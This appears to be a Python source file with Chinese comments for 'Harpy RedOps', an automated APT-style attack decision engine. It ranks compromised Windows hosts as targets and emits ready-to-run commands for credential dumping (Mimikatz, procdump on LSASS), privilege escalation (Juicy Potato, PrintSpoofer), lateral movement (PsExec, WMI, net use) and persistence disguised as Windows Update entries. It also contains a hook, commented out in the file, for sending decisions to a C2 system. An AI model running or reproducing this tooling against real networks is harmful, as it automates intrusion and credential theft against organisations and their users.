#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
🧠 Harpy RedOps - AI 決策模組 v1.0
自動化APT級紅隊攻擊決策引擎
"""

import os
import sys
import json
import time
import random
import logging
from datetime import datetime, timedelta
from typing import Dict, List, Optional, Tuple, Any
from dataclasses import dataclass, asdict
from enum import Enum
import requests
import sqlite3
import hashlib
import base64

# 配置日誌
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler('harpy_redops.log'),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger(__name__)

class AttackPhase(Enum):
    """攻擊階段枚舉"""
    RECONNAISSANCE = "reconnaissance"
    INITIAL_ACCESS = "initial_access"
    PERSISTENCE = "persistence"
    PRIVILEGE_ESCALATION = "privilege_escalation"
    LATERAL_MOVEMENT = "lateral_movement"
    CREDENTIAL_ACCESS = "credential_access"
    DISCOVERY = "discovery"
    EXFILTRATION = "exfiltration"
    COMMAND_AND_CONTROL = "command_and_control"

class TargetPriority(Enum):
    """目標優先級枚舉"""
    CRITICAL = "critical"      # 域控、金鑰伺服器
    HIGH = "high"             # 管理員工作站、文件伺服器
    MEDIUM = "medium"         # 一般工作站
    LOW = "low"               # 測試機器、邊緣設備

@dataclass
class HostInfo:
    """主機信息數據類"""
    hostname: str
    ip_address: str
    domain: str
    user: str
    privileges: List[str]
    os_version: str
    av_status: str
    edr_status: str
    processes: List[str]
    services: List[str]
    shares: List[str]
    trusts: List[str]
    last_seen: datetime
    notes: str
    risk_score: float = 0.0

@dataclass
class AttackDecision:
    """攻擊決策數據類"""
    target_host: str
    action: str
    command: str
    priority: int
    reasoning: str
    phase: AttackPhase
    estimated_time: int
    success_probability: float
    stealth_level: str

class HarpyAIEngine:
    """Harpy AI決策引擎主類"""
    
    def __init__(self):
        self.db_path = "harpy_redops.db"
        self.attack_history = []
        self.current_phase = AttackPhase.RECONNAISSANCE
        self.targets = {}
        self.attack_paths = []
        self.init_database()
        self.load_attack_patterns()
        
        # AI決策權重配置
        self.decision_weights = {
            'privilege_escalation': 0.9,
            'credential_dump': 0.8,
            'lateral_movement': 0.7,
            'persistence': 0.6,
            'discovery': 0.5,
            'exfiltration': 0.4
        }
        
        logger.info("🧠 Harpy AI決策引擎初始化完成")
    
    def init_database(self):
        """初始化數據庫"""
        try:
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            
            # 創建主機信息表
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS hosts (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    hostname TEXT UNIQUE,
                    ip_address TEXT,
                    domain TEXT,
                    user TEXT,
                    privileges TEXT,
                    os_version TEXT,
                    av_status TEXT,
                    edr_status TEXT,
                    processes TEXT,
                    services TEXT,
                    shares TEXT,
                    trusts TEXT,
                    last_seen TEXT,
                    notes TEXT,
                    risk_score REAL,
                    created_at TEXT
                )
            ''')
            
            # 創建攻擊決策表
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS attack_decisions (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    target_host TEXT,
                    action TEXT,
                    command TEXT,
                    priority INTEGER,
                    reasoning TEXT,
                    phase TEXT,
                    estimated_time INTEGER,
                    success_probability REAL,
                    stealth_level TEXT,
                    created_at TEXT,
                    executed_at TEXT,
                    status TEXT
                )
            ''')
            
            # 創建攻擊歷史表
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS attack_history (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    hostname TEXT,
                    action TEXT,
                    result TEXT,
                    timestamp TEXT,
                    success BOOLEAN
                )
            ''')
            
            conn.commit()
            conn.close()
            logger.info("✅ 數據庫初始化完成")
            
        except Exception as e:
            logger.error(f"❌ 數據庫初始化失敗: {e}")
    
    def load_attack_patterns(self):
        """載入攻擊模式庫"""
        self.attack_patterns = {
            'privilege_escalation': {
                'juicy_potato': {
                    'command': 'juicy_potato.exe -l 1337 -p cmd.exe -a "/c whoami"',
                    'success_rate': 0.7,
                    'stealth': 'medium'
                },
                'print_spoofer': {
                    'command': 'PrintSpoofer.exe -i -c cmd',
                    'success_rate': 0.6,
                    'stealth': 'medium'
                },
                'rogue_potato': {
                    'command': 'RoguePotato.exe -r 192.168.1.100 -e "cmd.exe"',
                    'success_rate': 0.5,
                    'stealth': 'low'
                }
            },
            'credential_dump': {
                'mimikatz': {
                    'command': 'mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"',
                    'success_rate': 0.8,
                    'stealth': 'low'
                },
                'procdump': {
                    'command': 'procdump.exe -accepteula -ma lsass.exe lsass.dmp',
                    'success_rate': 0.9,
                    'stealth': 'high'
                },
                'wdigest': {
                    'command': 'reg save HKLM\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\WDigest c:\\temp\\wdigest.hiv',
                    'success_rate': 0.7,
                    'stealth': 'high'
                }
            },
            'lateral_movement': {
                'psexec': {
                    'command': 'PsExec.exe -accepteula \\\\{target} -u {user} -p {pass} cmd.exe',
                    'success_rate': 0.6,
                    'stealth': 'medium'
                },
                'wmi': {
                    'command': 'wmic /node:"{target}" /user:"{user}" /password:"{pass}" process call create "cmd.exe"',
                    'success_rate': 0.5,
                    'stealth': 'high'
                },
                'smb': {
                    'command': 'net use \\\\{target}\\IPC$ /user:{user} {pass}',
                    'success_rate': 0.7,
                    'stealth': 'medium'
                }
            },
            'persistence': {
                'registry': {
                    'command': 'reg add "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run" /v "UpdateService" /t REG_SZ /d "C:\\Windows\\System32\\svchost.exe" /f',
                    'success_rate': 0.8,
                    'stealth': 'medium'
                },
                'wmi': {
                    'command': 'wmic /namespace:\\\\root\\subscription PATH __EventFilter CREATE Name="BypassFilter", EventNameSpace="root\\cimv2", QueryLanguage="WQL", Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA \"Win32_LocalTime\" AND TargetInstance.Second = 0"',
                    'success_rate': 0.6,
                    'stealth': 'high'
                },
                'scheduled_task': {
                    'command': 'schtasks /create /tn "WindowsUpdate" /tr "C:\\Windows\\System32\\svchost.exe" /sc onlogon /ru "SYSTEM"',
                    'success_rate': 0.7,
                    'stealth': 'medium'
                }
            }
        }
        logger.info("✅ 攻擊模式庫載入完成")
    
    def analyze_host_info(self, host_data: Dict) -> HostInfo:
        """分析主機信息並計算風險評分"""
        try:
            # 創建HostInfo對象
            host_info = HostInfo(
                hostname=host_data.get('hostname', ''),
                ip_address=host_data.get('ip_address', ''),
                domain=host_data.get('domain', ''),
                user=host_data.get('user', ''),
                privileges=host_data.get('privileges', []),
                os_version=host_data.get('os_version', ''),
                av_status=host_data.get('av_status', ''),
                edr_status=host_data.get('edr_status', ''),
                processes=host_data.get('processes', []),
                services=host_data.get('services', []),
                shares=host_data.get('shares', []),
                trusts=host_data.get('trusts', []),
                last_seen=datetime.now(),
                notes=host_data.get('notes', ''),
                risk_score=0.0
            )
            
            # 計算風險評分
            risk_score = self.calculate_risk_score(host_info)
            host_info.risk_score = risk_score
            
            # 保存到數據庫
            self.save_host_info(host_info)
            
            # 更新目標列表
            self.targets[host_info.hostname] = host_info
            
            logger.info(f"✅ 主機 {host_info.hostname} 分析完成，風險評分: {risk_score:.2f}")
            return host_info
            
        except Exception as e:
            logger.error(f"❌ 主機信息分析失敗: {e}")
            return None
    
    def calculate_risk_score(self, host_info: HostInfo) -> float:
        """計算主機風險評分"""
        risk_score = 0.0
        
        # 權限評分
        if 'Administrator' in host_info.privileges:
            risk_score += 0.3
        elif 'User' in host_info.privileges:
            risk_score += 0.1
        
        # 進程評分
        critical_processes = ['lsass.exe', 'winlogon.exe', 'services.exe']
        for proc in critical_processes:
            if proc in host_info.processes:
                risk_score += 0.2
        
        # 服務評分
        critical_services = ['NTDS', 'DNS', 'AD DS']
        for svc in critical_services:
            if svc in host_info.services:
                risk_score += 0.25
        
        # 信任關係評分
        if host_info.trusts:
            risk_score += 0.15
        
        # 防護狀態評分
        if host_info.av_status == 'Disabled':
            risk_score += 0.1
        if host_info.edr_status == 'Disabled':
            risk_score += 0.1
        
        # 限制最高分為1.0
        return min(risk_score, 1.0)
    
    def save_host_info(self, host_info: HostInfo):
        """保存主機信息到數據庫"""
        try:
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            
            cursor.execute('''
                INSERT OR REPLACE INTO hosts 
                (hostname, ip_address, domain, user, privileges, os_version, 
                 av_status, edr_status, processes, services, shares, trusts, 
                 last_seen, notes, risk_score, created_at)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            ''', (
                host_info.hostname,
                host_info.ip_address,
                host_info.domain,
                host_info.user,
                json.dumps(host_info.privileges),
                host_info.os_version,
                host_info.av_status,
                host_info.edr_status,
                json.dumps(host_info.processes),
                json.dumps(host_info.services),
                json.dumps(host_info.shares),
                json.dumps(host_info.trusts),
                host_info.last_seen.isoformat(),
                host_info.notes,
                host_info.risk_score,
                datetime.now().isoformat()
            ))
            
            conn.commit()
            conn.close()
            
        except Exception as e:
            logger.error(f"❌ 保存主機信息失敗: {e}")
    
    def generate_attack_decision(self, host_info: HostInfo) -> AttackDecision:
        """生成攻擊決策"""
        try:
            # 根據當前階段和主機信息生成決策
            if self.current_phase == AttackPhase.RECONNAISSANCE:
                decision = self._generate_recon_decision(host_info)
            elif self.current_phase == AttackPhase.INITIAL_ACCESS:
                decision = self._generate_initial_access_decision(host_info)
            elif self.current_phase == AttackPhase.PRIVILEGE_ESCALATION:
                decision = self._generate_privilege_escalation_decision(host_info)
            elif self.current_phase == AttackPhase.LATERAL_MOVEMENT:
                decision = self._generate_lateral_movement_decision(host_info)
            elif self.current_phase == AttackPhase.CREDENTIAL_ACCESS:
                decision = self._generate_credential_access_decision(host_info)
            elif self.current_phase == AttackPhase.PERSISTENCE:
                decision = self._generate_persistence_decision(host_info)
            else:
                decision = self._generate_default_decision(host_info)
            
            # 保存決策到數據庫
            self.save_attack_decision(decision)
            
            logger.info(f"✅ 為主機 {host_info.hostname} 生成攻擊決策: {decision.action}")
            return decision
            
        except Exception as e:
            logger.error(f"❌ 生成攻擊決策失敗: {e}")
            return None
    
    def _generate_recon_decision(self, host_info: HostInfo) -> AttackDecision:
        """生成情報收集決策"""
        actions = [
            "port_scan",
            "service_enumeration", 
            "share_discovery",
            "process_listing",
            "user_enumeration"
        ]
        
        action = random.choice(actions)
        
        if action == "port_scan":
            command = f"nmap -sS -sV -p- {host_info.ip_address}"
            reasoning = "執行端口掃描以發現開放服務"
        elif action == "service_enumeration":
            command = f"Get-Service | Where-Object {{$_.Status -eq 'Running'}}"
            reasoning = "枚舉運行中的服務以識別關鍵服務"
        elif action == "share_discovery":
            command = f"net view \\\\{host_info.hostname}"
            reasoning = "發現網路共享以尋找敏感文件"
        elif action == "process_listing":
            command = "Get-Process | Sort-Object CPU -Descending | Select-Object -First 10"
            reasoning = "列出高CPU使用率進程以識別關鍵應用"
        else:
            command = f"net user /domain"
            reasoning = "枚舉域用戶以了解組織結構"
        
        return AttackDecision(
            target_host=host_info.hostname,
            action=action,
            command=command,
            priority=5,
            reasoning=reasoning,
            phase=AttackPhase.RECONNAISSANCE,
            estimated_time=300,
            success_probability=0.9,
            stealth_level="high"
        )
    
    def _generate_privilege_escalation_decision(self, host_info: HostInfo) -> AttackDecision:
        """生成權限提升決策"""
        # 根據主機信息選擇最佳提權方法
        if 'lsass.exe' in host_info.processes and host_info.av_status != 'Running':
            action = "mimikatz_dump"
            command = "mimikatz.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" \"exit\""
            reasoning = "LSASS進程存在且AV未運行，使用Mimikatz提取憑證"
            success_prob = 0.8
        elif 'User' in host_info.privileges:
            action = "juicy_potato"
            command = "juicy_potato.exe -l 1337 -p cmd.exe -a \"/c whoami\""
            reasoning = "當前用戶權限，嘗試Juicy Potato提權"
            success_prob = 0.7
        else:
            action = "print_spoofer"
            command = "PrintSpoofer.exe -i -c cmd"
            reasoning = "嘗試Print Spoofer提權技術"
            success_prob = 0.6
        
        return AttackDecision(
            target_host=host_info.hostname,
            action=action,
            command=command,
            priority=8,
            reasoning=reasoning,
            phase=AttackPhase.PRIVILEGE_ESCALATION,
            estimated_time=600,
            success_probability=success_prob,
            stealth_level="medium"
        )
    
    def _generate_credential_access_decision(self, host_info: HostInfo) -> AttackDecision:
        """生成憑證獲取決策"""
        if host_info.av_status == 'Running':
            action = "procdump_lsass"
            command = "procdump.exe -accepteula -ma lsass.exe lsass.dmp"
            reasoning = "AV運行中，使用Procdump避免觸發警報"
            stealth = "high"
        else:
            action = "mimikatz_creds"
            command = "mimikatz.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" \"exit\""
            reasoning = "AV未運行，直接使用Mimikatz提取憑證"
            stealth = "low"
        
        return AttackDecision(
            target_host=host_info.hostname,
            action=action,
            command=command,
            priority=9,
            reasoning=reasoning,
            phase=AttackPhase.CREDENTIAL_ACCESS,
            estimated_time=300,
            success_probability=0.8,
            stealth_level=stealth
        )
    
    def _generate_lateral_movement_decision(self, host_info: HostInfo) -> AttackDecision:
        """生成橫向移動決策"""
        # 分析信任關係和網路拓撲
        if host_info.trusts:
            action = "trust_exploitation"
            command = f"nltest /trusted_domains"
            reasoning = "發現信任關係，嘗試跨域橫向移動"
            success_prob = 0.6
        elif host_info.shares:
            action = "share_enumeration"
            command = f"net view \\\\{host_info.hostname}"
            reasoning = "發現網路共享，嘗試通過共享進行橫向移動"
            success_prob = 0.7
        else:
            action = "network_discovery"
            command = "netstat -an | findstr LISTENING"
            reasoning = "執行網路發現以尋找橫向移動機會"
            success_prob = 0.5
        
        return AttackDecision(
            target_host=host_info.hostname,
            action=action,
            command=command,
            priority=7,
            reasoning=reasoning,
            phase=AttackPhase.LATERAL_MOVEMENT,
            estimated_time=900,
            success_probability=success_prob,
            stealth_level="medium"
        )
    
    def _generate_persistence_decision(self, host_info: HostInfo) -> AttackDecision:
        """生成持久化決策"""
        if 'Administrator' in host_info.privileges:
            action = "registry_persistence"
            command = 'reg add "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run" /v "UpdateService" /t REG_SZ /d "C:\\Windows\\System32\\svchost.exe" /f'
            reasoning = "管理員權限，在註冊表中建立持久化"
            success_prob = 0.9
        else:
            action = "scheduled_task_persistence"
            command = 'schtasks /create /tn "WindowsUpdate" /tr "C:\\Windows\\System32\\svchost.exe" /sc onlogon /ru "SYSTEM"'
            reasoning = "用戶權限，使用計劃任務建立持久化"
            success_prob = 0.7
        
        return AttackDecision(
            target_host=host_info.hostname,
            action=action,
            command=command,
            priority=6,
            reasoning=reasoning,
            phase=AttackPhase.PERSISTENCE,
            estimated_time=600,
            success_probability=success_prob,
            stealth_level="medium"
        )
    
    def _generate_default_decision(self, host_info: HostInfo) -> AttackDecision:
        """生成默認決策"""
        return AttackDecision(
            target_host=host_info.hostname,
            action="system_info",
            command="systeminfo",
            priority=3,
            reasoning="收集系統基本信息",
            phase=self.current_phase,
            estimated_time=120,
            success_probability=0.9,
            stealth_level="high"
        )
    
    def save_attack_decision(self, decision: AttackDecision):
        """保存攻擊決策到數據庫"""
        try:
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            
            cursor.execute('''
                INSERT INTO attack_decisions 
                (target_host, action, command, priority, reasoning, phase, 
                 estimated_time, success_probability, stealth_level, created_at)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            ''', (
                decision.target_host,
                decision.action,
                decision.command,
                decision.priority,
                decision.reasoning,
                decision.phase.value,
                decision.estimated_time,
                decision.success_probability,
                decision.stealth_level,
                datetime.now().isoformat()
            ))
            
            conn.commit()
            conn.close()
            
        except Exception as e:
            logger.error(f"❌ 保存攻擊決策失敗: {e}")
    
    def get_next_target(self) -> Optional[HostInfo]:
        """獲取下一個攻擊目標"""
        if not self.targets:
            return None
        
        # 按風險評分排序，優先攻擊高風險目標
        sorted_targets = sorted(
            self.targets.values(), 
            key=lambda x: x.risk_score, 
            reverse=True
        )
        
        # 過濾掉已經攻擊過的主機
        for target in sorted_targets:
            if not self._has_recent_attack(target.hostname):
                return target
        
        return None
    
    def _has_recent_attack(self, hostname: str, hours: int = 2) -> bool:
        """檢查主機是否在指定時間內被攻擊過"""
        try:
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            
            cursor.execute('''
                SELECT COUNT(*) FROM attack_history 
                WHERE hostname = ? AND timestamp > ?
            ''', (hostname, (datetime.now() - timedelta(hours=hours)).isoformat()))
            
            count = cursor.fetchone()[0]
            conn.close()
            
            return count > 0
            
        except Exception as e:
            logger.error(f"❌ 檢查攻擊歷史失敗: {e}")
            return False
    
    def update_attack_phase(self, new_phase: AttackPhase):
        """更新攻擊階段"""
        self.current_phase = new_phase
        logger.info(f"🔄 攻擊階段更新為: {new_phase.value}")
    
    def record_attack_result(self, hostname: str, action: str, result: str, success: bool):
        """記錄攻擊結果"""
        try:
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            
            cursor.execute('''
                INSERT INTO attack_history 
                (hostname, action, result, timestamp, success)
                VALUES (?, ?, ?, ?, ?)
            ''', (
                hostname,
                action,
                result,
                datetime.now().isoformat(),
                success
            ))
            
            conn.commit()
            conn.close()
            
            logger.info(f"📝 記錄攻擊結果: {hostname} - {action} - {'成功' if success else '失敗'}")
            
        except Exception as e:
            logger.error(f"❌ 記錄攻擊結果失敗: {e}")
    
    def generate_attack_report(self) -> Dict:
        """生成攻擊報告"""
        try:
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            
            # 統計主機信息
            cursor.execute('SELECT COUNT(*) FROM hosts')
            total_hosts = cursor.fetchone()[0]
            
            # 統計攻擊決策
            cursor.execute('SELECT COUNT(*) FROM attack_decisions')
            total_decisions = cursor.fetchone()[0]
            
            # 統計攻擊歷史
            cursor.execute('SELECT COUNT(*) FROM attack_history WHERE success = 1')
            successful_attacks = cursor.fetchone()[0]
            
            cursor.execute('SELECT COUNT(*) FROM attack_history WHERE success = 0')
            failed_attacks = cursor.fetchone()[0]
            
            # 獲取高風險主機
            cursor.execute('SELECT hostname, risk_score FROM hosts WHERE risk_score > 0.7 ORDER BY risk_score DESC')
            high_risk_hosts = cursor.fetchall()
            
            conn.close()
            
            report = {
                'timestamp': datetime.now().isoformat(),
                'summary': {
                    'total_hosts': total_hosts,
                    'total_decisions': total_decisions,
                    'successful_attacks': successful_attacks,
                    'failed_attacks': failed_attacks,
                    'success_rate': successful_attacks / (successful_attacks + failed_attacks) if (successful_attacks + failed_attacks) > 0 else 0
                },
                'current_phase': self.current_phase.value,
                'high_risk_hosts': [{'hostname': h[0], 'risk_score': h[1]} for h in high_risk_hosts],
                'recommendations': self._generate_recommendations()
            }
            
            logger.info("📊 攻擊報告生成完成")
            return report
            
        except Exception as e:
            logger.error(f"❌ 生成攻擊報告失敗: {e}")
            return {}
    
    def _generate_recommendations(self) -> List[str]:
        """生成攻擊建議"""
        recommendations = []
        
        if self.current_phase == AttackPhase.RECONNAISSANCE:
            recommendations.extend([
                "繼續收集網路拓撲信息",
                "識別關鍵資產和服務",
                "分析信任關係和權限結構"
            ])
        elif self.current_phase == AttackPhase.PRIVILEGE_ESCALATION:
            recommendations.extend([
                "嘗試多種提權技術",
                "利用系統配置錯誤",
                "尋找服務權限漏洞"
            ])
        elif self.current_phase == AttackPhase.LATERAL_MOVEMENT:
            recommendations.extend([
                "利用憑證進行橫向移動",
                "分析BloodHound圖譜",
                "尋找最佳攻擊路徑"
            ])
        elif self.current_phase == AttackPhase.CREDENTIAL_ACCESS:
            recommendations.extend([
                "提取LSASS進程中的憑證",
                "利用哈希傳遞攻擊",
                "建立Golden Ticket"
            ])
        
        return recommendations
    
    def run_ai_decision_cycle(self):
        """運行AI決策循環"""
        logger.info("🚀 啟動AI決策循環")
        
        while True:
            try:
                # 獲取下一個目標
                target = self.get_next_target()
                if not target:
                    logger.info("⏳ 暫無可用目標，等待新信息...")
                    time.sleep(30)
                    continue
                
                # 分析主機信息
                logger.info(f"🎯 分析目標: {target.hostname}")
                
                # 生成攻擊決策
                decision = self.generate_attack_decision(target)
                if decision:
                    logger.info(f"🧠 生成決策: {decision.action}")
                    logger.info(f"📋 命令: {decision.command}")
                    logger.info(f"💭 推理: {decision.reasoning}")
                    
                    # 這裡可以將決策發送給C2系統執行
                    # self.execute_decision(decision)
                
                # 檢查是否需要更新攻擊階段
                self._check_phase_transition()
                
                # 等待一段時間再進行下一輪決策
                time.sleep(60)
                
            except KeyboardInterrupt:
                logger.info("⏹️ 用戶中斷AI決策循環")
                break
            except Exception as e:
                logger.error(f"❌ AI決策循環錯誤: {e}")
                time.sleep(30)
    
    def _check_phase_transition(self):
        """檢查是否需要進行階段轉換"""
        # 這裡可以實現更複雜的階段轉換邏輯
        # 例如：當所有主機都被提權後，轉入橫向移動階段
        pass

def main():
    """主函數"""
    try:
        # 創建AI引擎實例
        ai_engine = HarpyAIEngine()
        
        # 示例：模擬主機信息
        sample_host = {
            'hostname': 'TARGET-PC01',
            'ip_address': '192.168.1.100',
            'domain': 'ACME.local',
            'user': 'john.doe',
            'privileges': ['User'],
            'os_version': 'Windows 10 Pro',
            'av_status': 'Running',
            'edr_status': 'Disabled',
            'processes': ['lsass.exe', 'explorer.exe', 'svchost.exe'],
            'services': ['DNS Client', 'Windows Update'],
            'shares': ['C$', 'IPC$'],
            'trusts': ['child.acme.local'],
            'notes': 'Discovered SMB shares'
        }
        
        # 分析主機信息
        host_info = ai_engine.analyze_host_info(sample_host)
        
        if host_info:
            # 生成攻擊決策
            decision = ai_engine.generate_attack_decision(host_info)
            
            if decision:
                print(f"\n🎯 攻擊目標: {decision.target_host}")
                print(f"🔄 攻擊階段: {decision.phase.value}")
                print(f"⚡ 攻擊動作: {decision.action}")
                print(f"💻 執行命令: {decision.command}")
                print(f"🧠 決策推理: {decision.reasoning}")
                print(f"⏱️ 預計時間: {decision.estimated_time}秒")
                print(f"📊 成功概率: {decision.success_probability:.2%}")
                print(f"🕵️ 隱身等級: {decision.stealth_level}")
        
        # 生成攻擊報告
        report = ai_engine.generate_attack_report()
        if report:
            print(f"\n📊 攻擊報告摘要:")
            print(f"🏠 總主機數: {report['summary']['total_hosts']}")
            print(f"🧠 總決策數: {report['summary']['total_decisions']}")
            print(f"✅ 成功攻擊: {report['summary']['successful_attacks']}")
            print(f"❌ 失敗攻擊: {report['summary']['failed_attacks']}")
            print(f"📈 成功率: {report['summary']['success_rate']:.2%}")
            print(f"🔄 當前階段: {report['current_phase']}")
        
        # 啟動AI決策循環（可選）
        # ai_engine.run_ai_decision_cycle()
        
    except Exception as e:
        logger.error(f"❌ 主程序執行失敗: {e}")

if __name__ == "__main__":
    main()
